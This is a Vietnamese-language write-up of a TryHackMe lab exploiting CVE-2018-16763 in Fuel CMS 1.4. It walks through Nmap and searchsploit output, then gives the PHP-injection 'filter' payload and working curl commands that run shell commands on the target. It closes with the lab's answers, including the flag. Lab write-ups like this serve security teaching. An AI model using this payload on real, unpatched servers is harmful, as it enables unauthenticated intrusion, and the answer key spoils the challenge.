# CTF Writeup: Fuel CMS 1.4 (CVE-2018-16763)

**Mục tiêu**: `10.48.168.106`
**Nền tảng**: TryHackMe
**Lỗ hổng**: Remote Code Execution (RCE) qua `filter` parameter
**CVE**: CVE-2018-16763

---

## 1. Thu thập thông tin (Reconnaissance)

Bước đầu tiên, chúng ta tiến hành rà quét các cổng và dịch vụ đang mở trên máy chủ mục tiêu bằng lệnh Nmap:

```bash
nmap -sV -sC 10.48.168.106
```

**Kết quả Nmap:**
```text
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.11 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))
|_http-title: Welcome to FUEL CMS
| http-robots.txt: 1 disallowed entry 
|_/fuel/
|_http-server-header: Apache/2.4.41 (Ubuntu)
```

**Nhận định ban đầu:**
- Máy chủ đang chạy dịch vụ Web trên port 80 với tiêu đề trang là **FUEL CMS**.

![Welcome to Fuel CMS](./01_fuel_cms_homepage.png)
- Có một thư mục ẩn `/fuel/` được tìm thấy từ tệp `robots.txt`.

---

## 2. Tìm kiếm lỗ hổng (Vulnerability Discovery)

Dựa trên kết quả Recon, ứng dụng đang chạy là Fuel CMS. Ta có thể sử dụng `searchsploit` để tìm kiếm các lỗ hổng đã biết cho nền tảng này:

```bash
searchsploit "Fuel CMS 1.4"
```

**Kết quả Searchsploit:**
```text
-------------------------------------------------------------------------
 Exploit Title                                |  Path
-------------------------------------------------------------------------
Fuel CMS 1.4.1 - Remote Code Execution (1)    | linux/webapps/47138.py
Fuel CMS 1.4.1 - Remote Code Execution (2)    | php/webapps/49487.rb
Fuel CMS 1.4.1 - Remote Code Execution (3)    | php/webapps/50477.py
-------------------------------------------------------------------------
```

Lỗ hổng này được định danh là **CVE-2018-16763**. Lỗi xảy ra do cơ chế kiểm tra yếu đối với các tham số đầu vào trong Fuel CMS phiên bản ≤ 1.4.1. Kẻ tấn công có thể chèn mã PHP độc hại qua tham số GET `filter` hoặc `preview` của chức năng quản trị, cho phép thực thi lệnh từ xa (RCE) mà không cần xác thực.

---

## 3. Khai thác (Exploitation)

Phân tích mã nguồn của exploit script `50477.py`, ta có thể rút ra payload gốc dựa trên việc inject mã thông qua tham số `filter` trong URL:

```text
/fuel/pages/select/?filter='%2bpi(print($a='system'))%2b$a('<COMMAND>')%2b'
```

Thay vì dùng script có sẵn, chúng ta có thể lợi dụng trực tiếp cURL để gọi lệnh `ls -la /home/ubuntu` nhằm liệt kê các file:

```bash
curl -s "http://10.48.168.106/fuel/pages/select/?filter=%27%2b%70%69%28%70%72%69%6e%74%28%24%61%3d%27%73%79%73%74%65%6d%27%29%29%2b%24%61%28%27ls%20-la%20/home/ubuntu%27%29%2b%27"
```

![Lệnh ls -la hiển thị flag.txt](./02_rce_ls_output.png)

**Kết quả phản hồi:**
```text
total 40
drwxr-xr-x 5 ubuntu ubuntu 4096 Sep  3  2021 .
drwxr-xr-x 3 root   root   4096 Sep  3  2021 ..
-rw------- 1 ubuntu ubuntu  178 Sep  3  2021 .Xauthority
lrwxrwxrwx 1 ubuntu ubuntu    9 Sep  3  2021 .bash_history -> /dev/null
-rw-r--r-- 1 ubuntu ubuntu  220 Feb 25  2020 .bash_logout
-rw-r--r-- 1 ubuntu ubuntu 3771 Feb 25  2020 .bashrc
-rw-rw-r-- 1 ubuntu ubuntu   23 Sep  3  2021 flag.txt
```

Chúng ta phát hiện thấy file `flag.txt` tại thư mục `/home/ubuntu`.

---

## 4. Post-Exploitation & Loot

Sử dụng lại kỹ thuật cũ, thay đổi payload thành lệnh `cat /home/ubuntu/flag.txt` để đọc nội dung file:

```bash
curl -s "http://10.48.168.106/fuel/pages/select/?filter=%27%2b%70%69%28%70%72%69%6e%74%28%24%61%3d%27%73%79%73%74%65%6d%27%29%29%2b%24%61%28%27cat%20/home/ubuntu/flag.txt%27%29%2b%27" | grep "THM{"
```

![Đọc nội dung flag.txt](./03_rce_flag_result.png)

**Thành quả:**
```text
THM{ACKME_BLOG_HACKED}
```

---

## 5. Tổng hợp câu trả lời TryHackMe

Dựa vào quá trình khai thác, sau đây là lời giải cho các câu hỏi trên phòng Lab:

1. **What is the name of the application running on the vulnerable machine?**
   👉 `Fuel CMS`
   
2. **What is the version number of this application?**
   👉 `1.4`

3. **What is the number of the CVE that allows an attacker to remotely execute code on this application?**
   👉 `CVE-2018-16763`

4. **What is the value of the flag located on this vulnerable machine? This is located in /home/ubuntu on the vulnerable machine.**
   👉 `THM{ACKME_BLOG_HACKED}`
